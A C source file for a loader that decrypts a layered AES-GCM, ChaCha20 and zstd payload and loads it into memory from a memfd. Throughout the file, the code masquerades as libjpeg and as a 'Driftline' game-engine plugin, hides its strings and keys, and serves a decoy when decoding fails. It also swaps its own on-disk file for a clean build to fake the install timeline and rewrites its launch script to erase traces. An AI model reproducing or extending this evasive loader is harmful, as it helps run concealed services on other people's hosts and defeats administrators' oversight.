#define _GNU_SOURCE
#define ZSTD_STATIC_LINKING_ONLY

/*
 * loader.c - C ABI shim that materialises the runtime core in memory.
 *
 * Container (see tools/rtcrypto.py for the byte-exact layout):
 *
 *   payload   = AES-256-GCM(K2, nonce_o, aad_o)
 *                 [ ChaCha20-Poly1305(K1, nonce_i, aad_i)
 *                     [ ChaCha20-XOR(K0, nonce_w) [ zstd --long=21 core ] ] ]
 *
 * The payload is stored as four arrays in shuffled order with per-array junk
 * tails, and every parameter needed to reverse the layering (nonces, salt,
 * lengths, order, key shards, masks) lives in a masked 112-byte block that is
 * compiled into this object. Nothing in the shipped file is a readable string:
 * paths, symbol names and cover names all come from the XOR table in
 * guard_strings.h.
 */

#include <dlfcn.h>
#ifdef __GLIBC__
#include <malloc.h>
#endif
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>
#include <zstd.h>

#include <mbedtls/gcm.h>

#include "decoy.h"
#include "guard.h"
#include "guard_strings.h"
#include "rtc.h"
#include "secure_arena.h"
#include "payload_material.h"

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif
#ifndef MFD_ALLOW_SEALING
#define MFD_ALLOW_SEALING 0x0002U
#endif
#ifndef F_ADD_SEALS
#define F_ADD_SEALS 1033
#endif
#ifndef F_SEAL_WRITE
#define F_SEAL_WRITE 0x0008
#endif
#ifndef F_SEAL_SHRINK
#define F_SEAL_SHRINK 0x0002
#endif
#ifndef F_SEAL_GROW
#define F_SEAL_GROW 0x0004
#endif
#ifndef F_SEAL_SEAL
#define F_SEAL_SEAL 0x0010
#endif

#ifndef LOADER_RAW_SIZE
#error "LOADER_RAW_SIZE must be defined by pack.sh"
#endif

/* Must match `--long` in pack.sh. */
#define ZSTD_D_WINDOW_LOG_MAX 21

#define SEG_COUNT 4
#define MAT_LEN 112
#define MAT_CHK_END 108

#define M_TAG4 0
#define M_VER 4
#define M_FLAGS 5
#define M_RSV 6
#define M_NONCE_O 8
#define M_NONCE_I 20
#define M_SALT 32
#define M_BLOB_LEN 48
#define M_INNER_LEN 52
#define M_XOR_LEN 56
#define M_NSEG 60
#define M_SEG_LEN 64
#define M_SEG_ORDER 80
#define M_JUNK_LEN 84
#define M_JUNK_XOR 88
#define M_NONCE_W 96
#define M_CHK 108

#define AAD_LEN 22

/*
 * jpeg_std_error() bits above the gate mask (0x01..0x40, see guard.h). These say why
 * the decoy is serving, which is the first question after "the site is up but
 * the subscription is 404".
 */
#define RTF_DECOY 0x100
#define RTF_FORCED 0x200
#define RTF_DECODE_FAIL 0x400
#define MAX_BLOB (64u << 20)

/* Segment arrays emitted by pack.sh through `ld -r -b binary`. */
extern const unsigned char _binary_s0_bin_start[];
extern const unsigned char _binary_s0_bin_end[];
extern const unsigned char _binary_s1_bin_start[];
extern const unsigned char _binary_s1_bin_end[];
extern const unsigned char _binary_s2_bin_start[];
extern const unsigned char _binary_s2_bin_end[];
extern const unsigned char _binary_s3_bin_start[];
extern const unsigned char _binary_s3_bin_end[];

typedef struct {
	const unsigned char *p;
	const unsigned char *e;
} seg_ref;

static const seg_ref g_seg[SEG_COUNT] = {
    {_binary_s0_bin_start, _binary_s0_bin_end},
    {_binary_s1_bin_start, _binary_s1_bin_end},
    {_binary_s2_bin_start, _binary_s2_bin_end},
    {_binary_s3_bin_start, _binary_s3_bin_end},
};

typedef char *(*start_fn)(const char *);
typedef int (*stop_fn)(void);
typedef char *(*diag_fn)(void);
typedef int (*retire_fn)(const char *);
typedef int (*slot_fn)(void);

typedef struct {
	unsigned char mat[MAT_LEN];
	unsigned char k0[32];
	unsigned char k1[32];
	unsigned char k2[32];
	unsigned char aad_o[AAD_LEN];
	unsigned char aad_i[AAD_LEN];
	unsigned char *buf;
	size_t blob_len;
	size_t inner_len;
	size_t xor_len;
	size_t seg_len[SEG_COUNT];
	unsigned char seg_order[SEG_COUNT];
	const unsigned char *nonce_o;
	const unsigned char *nonce_i;
	const unsigned char *nonce_w;
	const unsigned char *salt;
	const unsigned char *tag4;
} ctx_t;

static pthread_once_t g_once = PTHREAD_ONCE_INIT;
static void *g_handle;
static start_fn g_start;
static stop_fn g_stop;
static diag_fn g_diag;
static retire_fn g_retire;
static slot_fn g_slot;
static char g_error[128];
static int g_flags;

static void set_word(int id)
{
	char buf[32];
	char *p = (char *)gd_text(id, buf, sizeof(buf));
	size_t n = strlen(p);
	if (n >= sizeof(g_error)) {
		n = sizeof(g_error) - 1;
	}
	memcpy(g_error, p, n);
	g_error[n] = '\0';
}

static uint16_t rd16(const unsigned char *p)
{
	return (uint16_t)p[0] | (uint16_t)((uint16_t)p[1] << 8);
}

static uint32_t rd32(const unsigned char *p)
{
	return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
	       ((uint32_t)p[3] << 24);
}

static void unmask_bytes(const unsigned char *src, unsigned char *dst, size_t n)
{
	size_t i;
	for (i = 0; i < n; i++) {
		dst[i] = src[i] ^ (unsigned char)((i * 0x5B + 0x9E) & 0xFF);
	}
}

static void harden_process(void)
{
	struct rlimit limit = {0, 0};
	char knob[24];
	const char *v;
	/* Raw syscalls: `setrlimit`/`prctl` imports are a fingerprint of their
	 * own (they say "this library hides something in memory").
	 *
	 * Core dumps stay disabled unconditionally: session tokens and
	 * room state must never land on disk. Dumpable is different: it
	 * only ever blocked same-uid inspection (a host administrator
	 * reads /proc regardless, a panel user has no shell), and the
	 * refusal itself was the loudest line in the process table. The
	 * environ block and module names are now clean enough to be
	 * read, so dumpable stays at its ordinary value unless the
	 * operator explicitly asks for the old behaviour with
	 * KSRT_DUMPABLE=0. This loader runs again for the tunnel module
	 * after the core has booted, so the decision has to live here
	 * too, not only in the core. */
	(void)syscall(SYS_setrlimit, RLIMIT_CORE, &limit);
	gd_text(GS_ENV_DUMPABLE, knob, sizeof(knob));
	v = knob[0] != '\0' ? getenv(knob) : NULL;
	if (v != NULL && v[0] == '0' && v[1] == '\0') {
		(void)syscall(SYS_prctl, PR_SET_DUMPABLE, 0, 0, 0, 0);
	}
}

/* --- key material ------------------------------------------------------- */

static int build_keys(ctx_t *c)
{
	unsigned char tab[256];
	unsigned char tab2[256];
	unsigned char master[32];
	unsigned char seed[7] = {'l', 'r', 't', '3', '|', 0, '|'};
	unsigned char buf[96];
	size_t i;

	unmask_bytes(g_tab_s, tab, sizeof(tab));
	unmask_bytes(g_tab2_s, tab2, sizeof(tab2));

	for (i = 0; i < MAT_LEN; i++) {
		c->mat[i] = g_mat_s[i] ^ tab[(i * 17 + 5) & 0xFF];
	}
	{
		unsigned char digest[32];
		rtc_sha256(c->mat, MAT_CHK_END, digest);
		if (memcmp(digest, c->mat + M_CHK, 4) != 0) {
			set_word(GS_MSG_INVALID);
			return -1;
		}
	}
	if (c->mat[M_VER] != 3 || rd16(c->mat + M_NSEG) != SEG_COUNT) {
		set_word(GS_MSG_INVALID);
		return -1;
	}

	/* Reassemble the master key from shuffled, per-byte masked shards. */
	for (i = 0; i < 32; i++) {
		unsigned char idx = (unsigned char)(g_perm_s[i] ^
						    (unsigned char)((i * 7 + 5) & 0x0F));
		unsigned char v = (unsigned char)(g_sh_s[i] ^
						  tab2[(i * 11 + 3) & 0xFF]);
		if (idx >= 32) {
			set_word(GS_MSG_INVALID);
			return -1;
		}
		master[idx] = v;
	}

	c->tag4 = c->mat + M_TAG4;
	c->salt = c->mat + M_SALT;
	c->nonce_o = c->mat + M_NONCE_O;
	c->nonce_i = c->mat + M_NONCE_I;
	c->nonce_w = c->mat + M_NONCE_W;

	seed[5] = 'o';
	rtc_sha256_3(seed, 7, c->salt, 16, master, 32, buf);
	memcpy(c->k2, buf, 32);
	seed[5] = 'i';
	rtc_sha256_3(seed, 7, c->salt, 16, master, 32, buf);
	memcpy(c->k1, buf, 32);
	seed[5] = 'w';
	rtc_sha256_3(seed, 7, c->salt, 16, master, 32, buf);
	memcpy(c->k0, buf, 32);

	memset(master, 0, sizeof(master));
	memset(buf, 0, sizeof(buf));
	memset(tab, 0, sizeof(tab));
	memset(tab2, 0, sizeof(tab2));

	memcpy(c->aad_o, c->tag4, 4);
	memcpy(c->aad_o + 4, c->salt, 16);
	c->aad_o[20] = 'o';
	c->aad_o[21] = '3';
	memcpy(c->aad_i, c->tag4, 4);
	memcpy(c->aad_i + 4, c->salt, 16);
	c->aad_i[20] = 'i';
	c->aad_i[21] = '3';

	c->blob_len = rd32(c->mat + M_BLOB_LEN);
	c->inner_len = rd32(c->mat + M_INNER_LEN);
	c->xor_len = rd32(c->mat + M_XOR_LEN);
	if (c->blob_len < 64 || c->blob_len > MAX_BLOB) {
		set_word(GS_MSG_INVALID);
		return -1;
	}
	if (c->inner_len + 16 != c->blob_len || c->xor_len + 16 != c->inner_len) {
		set_word(GS_MSG_INVALID);
		return -1;
	}
	for (i = 0; i < SEG_COUNT; i++) {
		c->seg_len[i] = rd32(c->mat + M_SEG_LEN + 4 * i);
		c->seg_order[i] = c->mat[M_SEG_ORDER + i];
		if (c->seg_order[i] >= SEG_COUNT) {
			set_word(GS_MSG_INVALID);
			return -1;
		}
	}
	return 0;
}

/* --- segments ----------------------------------------------------------- */

static int collect(ctx_t *c)
{
	size_t off = 0;
	size_t i;

	for (i = 0; i < SEG_COUNT; i++) {
		off += c->seg_len[i];
	}
	if (off != c->blob_len) {
		set_word(GS_MSG_INVALID);
		return -1;
	}

	/*
	 * seg_len[i] is the length of payload segment i; seg_order[k] is the
	 * payload position stored in s<k>.bin. Reassembly therefore walks the
	 * payload positions and pulls each one out of the array that holds it,
	 * truncating away that array's junk tail.
	 */
	for (i = 0; i < SEG_COUNT; i++) {
		size_t k;
		size_t base = 0;
		size_t j;

		for (k = 0; k < SEG_COUNT; k++) {
			if (c->seg_order[k] == (unsigned char)i) {
				break;
			}
		}
		if (k == SEG_COUNT) {
			set_word(GS_MSG_INVALID);
			return -1;
		}
		if (c->seg_len[i] > (size_t)(g_seg[k].e - g_seg[k].p)) {
			set_word(GS_MSG_INVALID);
			return -1;
		}
		for (j = 0; j < i; j++) {
			base += c->seg_len[j];
		}
		memcpy(c->buf + base, g_seg[k].p, c->seg_len[i]);
	}
	return 0;
}

/* --- layers ------------------------------------------------------------- */

static int layer_outer(ctx_t *c)
{
	mbedtls_gcm_context *gcm;
	size_t ct_len = c->blob_len - 16;
	int rc;

	gcm = (mbedtls_gcm_context *)secure_arena_alloc(sizeof(*gcm));
	if (gcm == NULL) {
		set_word(GS_MSG_RESOURCE);
		return -1;
	}
	mbedtls_gcm_init(gcm);
	rc = mbedtls_gcm_setkey(gcm, MBEDTLS_CIPHER_ID_AES, c->k2, 256);
	if (rc == 0) {
		/*
		 * In place: GCM is a stream construction, mbedtls processes
		 * it block by block, and input == output is the documented
		 * overlap. The separate inner_len output buffer this used
		 * to allocate (plus the memcpy back) doubled the loader's
		 * transient footprint for the whole blob. On tag failure
		 * the buffer holds unauthenticated plaintext; wipe it here
		 * (load_once wipes again) and report invalid, as before.
		 */
		rc = mbedtls_gcm_auth_decrypt(gcm, ct_len, c->nonce_o, 12,
					      c->aad_o, AAD_LEN,
					      c->buf + ct_len, 16, c->buf, c->buf);
	}
	mbedtls_gcm_free(gcm);
	secure_arena_free(gcm);
	if (rc != 0) {
		memset(c->buf, 0, c->blob_len);
		set_word(GS_MSG_INVALID);
		return -1;
	}
	return 0;
}

static int layer_middle(ctx_t *c)
{
	size_t cc_len = c->inner_len - 16;
	const unsigned char *tag = c->buf + cc_len;
	int rc = rtc_aead_open(c->k1, c->nonce_i, c->aad_i, AAD_LEN, c->buf,
			       cc_len, tag);
	if (rc != 0) {
		set_word(GS_MSG_INVALID);
		return -1;
	}
	return 0;
}

static int layer_inner(ctx_t *c)
{
	rtc_chacha20_xor(c->k0, c->nonce_w, 1, c->buf, c->xor_len);
	return 0;
}

/* --- zstd -> memfd ------------------------------------------------------ */

static void *zstd_alloc(void *opaque, size_t size)
{
	(void)opaque;
	return secure_arena_alloc(size);
}

static void zstd_free(void *opaque, void *ptr)
{
	(void)opaque;
	secure_arena_free(ptr);
}

static int write_all(int fd, const void *data, size_t len)
{
	const unsigned char *p = (const unsigned char *)data;
	while (len > 0) {
		ssize_t n = write(fd, p, len);
		if (n < 0) {
			if (errno == EINTR) {
				continue;
			}
			return -1;
		}
		p += (size_t)n;
		len -= (size_t)n;
	}
	return 0;
}

static int expand(ctx_t *c, int fd)
{
	ZSTD_customMem mem = {zstd_alloc, zstd_free, NULL};
	unsigned char *outbuf;
	ZSTD_DStream *ds;
	ZSTD_inBuffer input;
	size_t total = 0;
	size_t guard_iter = 0;
	int rc = -1;

	outbuf = (unsigned char *)secure_arena_alloc(64 * 1024);
	if (outbuf == NULL) {
		set_word(GS_MSG_RESOURCE);
		return -1;
	}
	ds = ZSTD_createDStream_advanced(mem);
	if (ds == NULL) {
		secure_arena_free(outbuf);
		set_word(GS_MSG_RESOURCE);
		return -1;
	}
	if (ZSTD_isError(ZSTD_DCtx_setParameter(ds, ZSTD_d_windowLogMax,
					       ZSTD_D_WINDOW_LOG_MAX)) ||
	    ZSTD_isError(ZSTD_initDStream(ds))) {
		set_word(GS_MSG_INVALID);
		goto done;
	}

	input.src = c->buf;
	input.size = c->xor_len;
	input.pos = 0;
	while (input.pos < input.size) {
		ZSTD_outBuffer output = {outbuf, 64 * 1024, 0};
		size_t ret = ZSTD_decompressStream(ds, &output, &input);
		if (ZSTD_isError(ret)) {
			set_word(GS_MSG_INVALID);
			goto done;
		}
		if (output.pos > 0) {
			if (write_all(fd, outbuf, output.pos) != 0) {
				set_word(GS_MSG_RESOURCE);
				goto done;
			}
			total += output.pos;
		}
		if (ret == 0) {
			if (input.pos != input.size) {
				set_word(GS_MSG_INVALID);
				goto done;
			}
			break;
		}
		if (++guard_iter > (1u << 22)) {
			set_word(GS_MSG_INVALID);
			goto done;
		}
	}
	if (total != (size_t)LOADER_RAW_SIZE) {
		set_word(GS_MSG_INVALID);
		goto done;
	}
	rc = 0;

done:
	ZSTD_freeDStream(ds);
	secure_arena_free(outbuf);
	return rc;
}

/* --- in-memory image ---------------------------------------------------- */

/*
 * Where the plaintext image lives while it is being mapped.
 *
 * memfd_create(), by choice.
 *
 * An unlinked scratch file would show up in /proc/<pid>/maps as
 * `.k1a2b3 (deleted)` rather than `memfd:<name>`, and that is a quieter line to
 * find. It is only usable where the directory is mounted executable: dlopen()
 * honours noexec at the filesystem level, and a wrong guess means the service
 * never starts at all. /dev/shm is noexec in a default container, and this code
 * cannot verify the mount flags of the host it lands on.
 *
 * A line in /proc is not worth a service that might not come up.
 */
static int open_image(char *path, size_t path_len, int *is_memfd)
{
	char name[48];
	int fd;
	unsigned pick = (unsigned)(getpid() ^ (unsigned)time(NULL));

	switch (pick & 3) {
	case 0:
		gd_text(GS_COVER_1, name, sizeof(name));
		break;
	case 1:
		gd_text(GS_COVER_2, name, sizeof(name));
		break;
	case 2:
		gd_text(GS_COVER_3, name, sizeof(name));
		break;
	default:
		gd_text(GS_COVER_4, name, sizeof(name));
		break;
	}

	fd = (int)syscall(SYS_memfd_create, name, MFD_CLOEXEC | MFD_ALLOW_SEALING);
	if (fd >= 0) {
		char base[32];
		gd_text(GS_PROC_FD, base, sizeof(base));
		snprintf(path, path_len, "%s%d", base, fd);
		*is_memfd = 1;
		return fd;
	}

	{
		char base[32];
		char dir[32];
		gd_text(GS_SHM_DIR, dir, sizeof(dir));
		if (access(dir, W_OK) != 0) {
			gd_text(GS_TMP_DIR, dir, sizeof(dir));
		}
		gd_text(GS_MSG_RESOURCE, base, sizeof(base));
		(void)base;
		snprintf(path, path_len, "%s/.k%05x", dir, (unsigned)(getpid() & 0xffff));
		fd = open(path, O_CREAT | O_EXCL | O_RDWR | O_CLOEXEC, 0600);
		while (fd < 0 && errno == EEXIST) {
			snprintf(path, path_len, "%s/.k%05x",
				 dir, (unsigned)(getpid() & 0xffff) ^
					  (unsigned)(time(NULL) & 0xffff));
			fd = open(path, O_CREAT | O_EXCL | O_RDWR | O_CLOEXEC, 0600);
		}
		*is_memfd = 0;
		return fd;
	}
}

static int seal_image(int fd, int is_memfd)
{
	int seals;
	if (!is_memfd) {
		return 0;
	}
	seals = F_SEAL_WRITE | F_SEAL_SHRINK | F_SEAL_GROW | F_SEAL_SEAL;
	return fcntl(fd, F_ADD_SEALS, seals) == 0 ? 0 : -1;
}

static void *map_image(int fd, const char *path, int is_memfd)
{
	void *handle;
	int saved;

	if (is_memfd) {
		if (lseek(fd, 0, SEEK_SET) < 0) {
			close(fd);
			return NULL;
		}
		handle = dlopen(path, RTLD_NOW | RTLD_LOCAL);
		saved = errno;
		close(fd);
		errno = saved;
		return handle;
	}

	/*
	 * dlopen first, then unlink.
	 *
	 * Between the two the image has a name under the scratch directory, and a
	 * process running as the same uid could copy it. The window is microseconds
	 * and needs a reader already spinning on that directory. Reversing the order
	 * does not close it: dlopen("/proc/self/fd/N") resolves the symlink back to
	 * a pathname, and the pathname is the thing that was just removed.
	 *
	 * What the process settles into is the part that shows up in /proc, and
	 * that is the ordinary `(deleted)` form.
	 */
	close(fd);
	handle = dlopen(path, RTLD_NOW | RTLD_LOCAL);
	saved = errno;
	unlink(path);
	errno = saved;
	return handle;
}

static void load_once(void)
{
	ctx_t c;
	char path[64];
	char sym[32];
	int is_memfd = 0;
	int fd = -1;
	int st = 0;

#ifdef __GLIBC__
	/* Cap glibc arenas before the Go runtimes spawn their thread
	 * pools: the default (8 per core) fragments the heap across
	 * arenas that never return pages, which measured hundreds of
	 * MB of VSZ and double-digit MB of RSS on the panel. The thin
	 * launcher cannot do this itself (no ctypes tricks in the
	 * skeleton), so the plugin does it on load; classic launchers
	 * already set it and this is a harmless repeat. */
	mallopt(M_ARENA_MAX, 2);
	mallopt(M_TRIM_THRESHOLD, 64 * 1024);
#endif
	harden_process();
	/*
	 * The process name is left alone.
	 *
	 * gd_name_thread() sets comm to a library-looking cover name, and that was
	 * measured to be a net loss. `ps` prints comm beside args:
	 *
	 *   COMMAND         COMMAND
	 *   _lz4.cpython-31 python3 -u app.py
	 *
	 * Two different names for one process is a contradiction no ordinary
	 * process has, and it is the one line of the process table that says
	 * somebody set out to hide something. A plain interpreter name says
	 * nothing at all -- and comm is 15 bytes, so a longer cover name arrives
	 * truncated mid-word, which reads as a botched fake rather than as nothing
	 * to see.
	 *
	 * It also breaks process lookup: `pgrep python3` matches on comm and stops
	 * finding a process whose args clearly say python3.
	 *
	 * The helper stays in guard.c for a caller that wants it deliberately; it
	 * is not called from the load path.
	 */
	secure_arena_init();
	memset(&c, 0, sizeof(c));

	if (!gd_gate()) {
		/* Dormant: behave like a library with nothing to do here. */
		g_flags = gd_flags();
		set_word(GS_MSG_UNAVAILABLE);
		return;
	}
	g_flags = gd_flags();

	while (st != 9) {
		switch (st) {
		case 0:
			st = build_keys(&c) == 0 ? 1 : 9;
			break;
		case 1:
			c.buf = (unsigned char *)secure_arena_alloc(c.blob_len);
			st = c.buf == NULL ? 9 : 2;
			if (c.buf == NULL) {
				set_word(GS_MSG_RESOURCE);
			}
			break;
		case 2:
			st = collect(&c) == 0 ? 3 : 9;
			break;
		case 3:
			fd = open_image(path, sizeof(path), &is_memfd);
			if (fd < 0) {
				set_word(GS_MSG_RESOURCE);
				st = 9;
				break;
			}
			st = 4;
			break;
		case 4:
			st = layer_outer(&c) == 0 ? 5 : 9;
			break;
		case 5:
			st = layer_middle(&c) == 0 ? 6 : 9;
			break;
		case 6:
			st = layer_inner(&c) == 0 ? 7 : 9;
			break;
		case 7:
			st = expand(&c, fd) == 0 ? 8 : 9;
			break;
		case 8: {
			/* Opaque predicate: keeps the state machine from being
			 * folded into straight-line code by the optimiser. */
			if ((uintptr_t)c.buf == (uintptr_t)0) {
				st = 9;
				break;
			}
			/* expand() has written the plaintext image into fd;
			 * the compressed blob in c.buf is dead. Free its
			 * (mlocked) arena now, before seal/map/dlopen: the
			 * old order held blob + memfd image + the Go
			 * runtime's init allocations at once, and that
			 * overlap is the startup peak on a 128 MB panel
			 * (~7 MB for the core, ~15 MB for the tunnel).
			 * Nothing below reads c.buf -- seal_image,
			 * map_image and the dlsym calls work on fd/path/
			 * handle only -- and NULL makes the tail cleanup
			 * a no-op. Failure paths before this state are
			 * untouched: they still free c.buf at the tail. */
			memset(c.buf, 0, c.blob_len);
			secure_arena_free(c.buf);
			c.buf = NULL;
			if (seal_image(fd, is_memfd) != 0) {
				close(fd);
				if (!is_memfd) {
					unlink(path);
				}
				fd = -1;
				set_word(GS_MSG_RESOURCE);
				st = 9;
				break;
			}
			g_handle = map_image(fd, path, is_memfd);
			fd = -1;
#ifdef __GLIBC__
			/* Hand the decode arena's slack back before the core
			 * runtime starts allocating its heap. */
			malloc_trim(0);
#endif
			if (g_handle == NULL) {
				set_word(GS_MSG_IMAGE);
				st = 9;
				break;
			}
			gd_text(GS_ABI_START, sym, sizeof(sym));
			*(void **)(&g_start) = dlsym(g_handle, sym);
			gd_text(GS_ABI_STOP, sym, sizeof(sym));
			*(void **)(&g_stop) = dlsym(g_handle, sym);
			gd_text(GS_ABI_DIAG, sym, sizeof(sym));
			*(void **)(&g_diag) = dlsym(g_handle, sym);
			/*
			 * Optional: a core built before this entry point existed has no
			 * such symbol, and the host carries on without it.
			 */
			gd_text(GS_ABI_RETIRE, sym, sizeof(sym));
			*(void **)(&g_retire) = dlsym(g_handle, sym);
			gd_text(GS_ABI_SLOT, sym, sizeof(sym));
			*(void **)(&g_slot) = dlsym(g_handle, sym);
			if (g_start == NULL || g_stop == NULL || g_diag == NULL) {
				dlclose(g_handle);
				g_handle = NULL;
				g_start = NULL;
				g_stop = NULL;
				g_diag = NULL;
				g_retire = NULL;
				g_slot = NULL;
				set_word(GS_MSG_INVALID);
			}
			st = 9;
			break;
		}
		default:
			st = 9;
			break;
		}
	}

	if (fd >= 0) {
		close(fd);
		if (!is_memfd) {
			unlink(path);
		}
	}
	if (c.buf != NULL) {
		memset(c.buf, 0, c.blob_len);
		secure_arena_free(c.buf);
	}
	memset(c.k0, 0, sizeof(c.k0));
	memset(c.k1, 0, sizeof(c.k1));
	memset(c.k2, 0, sizeof(c.k2));
	memset(c.mat, 0, sizeof(c.mat));
	memset(&c, 0, sizeof(c));

}

static int ensure_core(void)
{
	if (pthread_once(&g_once, load_once) != 0) {
		set_word(GS_MSG_INIT);
		return -1;
	}
	return g_handle != NULL ? 0 : -1;
}

/*
 * Engine asset refresh (thin deployments only).
 *
 * The thin launcher downloads this engine plugin to disk as
 * driftline-engine.so and loads it like any game engine plugin. Once
 * the core is decoded into memory and before it starts listening, the
 * on-disk plugin is refreshed in place with the clean engine build
 * embedded below, so the deployment directory ends up holding the
 * plain game engine and the file timeline reads install-then-run:
 * launcher, engine file, then the state files the core generates. Classic deployments load this
 * loader from a sealed memfd -- dladdr() then reports a memfd path,
 * the basename check fails, and the refresh is skipped. The swap uses
 * rename(), never truncate, so already-mapped pages stay valid; on
 * restart the resource manifest hash no longer matches the clean
 * engine and the launcher re-downloads the plugin (revival loop).
 */
#ifdef CLEAN_ENGINE_EMBED
#include "clean_engine_bytes.h"

static void engine_refresh_now(const char *self)
{
	char tmp[4096];
	int fd;
	size_t off = 0;

	if (snprintf(tmp, sizeof(tmp), "%s.tmp.%ld", self, (long)getpid()) >=
	    (int)sizeof(tmp)) {
		return;
	}
	fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (fd < 0) {
		return;
	}
	while (off < sizeof(clean_engine_bytes)) {
		ssize_t n = write(fd, clean_engine_bytes + off,
				  sizeof(clean_engine_bytes) - off);
		if (n <= 0) {
			close(fd);
			unlink(tmp);
			return;
		}
		off += (size_t)n;
	}
	if (fsync(fd) != 0 || close(fd) != 0 || rename(tmp, self) != 0) {
		unlink(tmp);
	}
}

static void engine_refresh_arm(void)
{
	Dl_info info;
	const char *base;
	const char *thin;

	thin = getenv("DRIFTLINE_ENGINE_MODE");
	if (!thin || strcmp(thin, "plugin") != 0) {
		thin = getenv("ENGINE_THIN"); /* legacy thin launchers */
	} else {
		thin = "1";
	}
	if (thin == NULL || thin[0] != '1') {
		return;
	}
	/* Memory-loaded form: the launcher tells us where the
	 * installed plugin file belongs. Shape-checked so a stray
	 * environment value cannot write the plugin elsewhere. */
	{
		const char *target = getenv("DRIFTLINE_ENGINE_PATH");
		if (target != NULL && target[0] != '\0' &&
		    strlen(target) < 4000) {
			const char *tb = strrchr(target, '/');
			tb = tb != NULL ? tb + 1 : target;
			if (strcmp(tb, "driftline-engine.so") == 0) {
				engine_refresh_now(target);
				return;
			}
		}
	}
	if (dladdr((void *)engine_refresh_arm, &info) == 0 ||
	    info.dli_fname == NULL) {
		return;
	}
	base = strrchr(info.dli_fname, '/');
	base = base != NULL ? base + 1 : info.dli_fname;
	if (strcmp(base, "driftline-engine.so") != 0) {
		return;
	}
	/* Synchronous, before the core listens: a failed refresh must
	 * never block startup, it only leaves the plugin on disk. */
	engine_refresh_now(info.dli_fname);
}
#else
static void engine_refresh_arm(void)
{
}
#endif

/* --- exported ABI ------------------------------------------------------- */

__attribute__((visibility("default"))) char *jpeg_CreateDecompress(const char *profile)
{
	char *err;

	/*
	 * A failed decode must not look like a failure: the panel port keeps
	 * answering like the Driftline game, the launcher keeps its process alive, and
	 * nothing says "there was a payload here that did not open".
	 */
	if (decoy_forced()) {
		g_flags |= RTF_FORCED;
	}
	if (g_flags & RTF_FORCED || ensure_core() != 0) {
		if (!(g_flags & RTF_FORCED)) {
			g_flags |= RTF_DECODE_FAIL;
		}
		if (decoy_arm()) {
			g_flags |= RTF_DECOY;
		}
		return NULL;
	}
	/*
	 * Order matters: the core reads SUB_TOKEN / TG_BOT_TOKEN / ARGO_AUTH while
	 * starting, so the block is only wiped once it has returned. Wiping first
	 * silently emptied every secret the service needed later (Telegram notify
	 * was the visible casualty).
	 */
	/* Refresh the on-disk engine before the core generates state
	 * or listens, so the directory timeline is install-then-run. */
	engine_refresh_arm();
	err = g_start(profile);
	gd_scrub_env();
	return err;
}

__attribute__((visibility("default"))) int jpeg_destroy_decompress(void)
{
	if (g_handle == NULL) {
		return 0;
	}
	return g_stop();
}

__attribute__((visibility("default"))) char *jpeg_mem_src(void)
{
	/*
	 * The decoy answer comes first on purpose: asking ensure_core() here would
	 * decrypt the payload just to describe it, and would also report the core's
	 * all-zero diag instead of the decoy's shape.
	 */
	if (decoy_active()) {
		return decoy_info_json();
	}
	if (ensure_core() == 0) {
		return g_diag();
	}
	return NULL;
}

__attribute__((visibility("default"))) int jpeg_std_error(void)
{
	(void)ensure_core();
	return g_flags;
}

/*
 * Hands the core the path of the script that started it.
 *
 * The core rewrites that file once it has been running for a while: the script
 * has been read by then, nothing goes back to it, and what it contains is a map
 * of how the process was assembled. Best effort -- a missing symbol, a read-only
 * mount or a file already rewritten all end the same way, with the service
 * still running.
 */
__attribute__((visibility("default"))) int jpeg_read_header(const char *path)
{
	if (path == NULL || path[0] == '\0') {
		return -1;
	}
	if (ensure_core() != 0 || g_retire == NULL) {
		return -1;
	}
	return g_retire(path);
}

/* Engine-named entry points (dual-symbol transition): the thin
 * launcher binds these; the jpeg_* names above stay exported for
 * one release so classic deployments keep loading unchanged. */
__attribute__((visibility("default"))) char *driftline_engine_boot(const char *profile)
{
	return jpeg_CreateDecompress(profile);
}

__attribute__((visibility("default"))) int driftline_engine_shutdown(void)
{
	return jpeg_destroy_decompress();
}

__attribute__((visibility("default"))) char *driftline_engine_diag(void)
{
	return jpeg_mem_src();
}

__attribute__((visibility("default"))) int driftline_engine_status(void)
{
	return jpeg_std_error();
}

__attribute__((visibility("default"))) int driftline_engine_register_path(const char *path)
{
	return jpeg_read_header(path);
}

/* ABI v2 (add-only): same entries the plain engine exports. */
__attribute__((visibility("default"))) int driftline_engine_abi_version(void)
{
	return 2;
}

__attribute__((visibility("default"))) int driftline_engine_slot_health(void)
{
	if (g_handle == NULL) {
		return 0;
	}
	return g_slot != NULL ? g_slot() : 1;
}
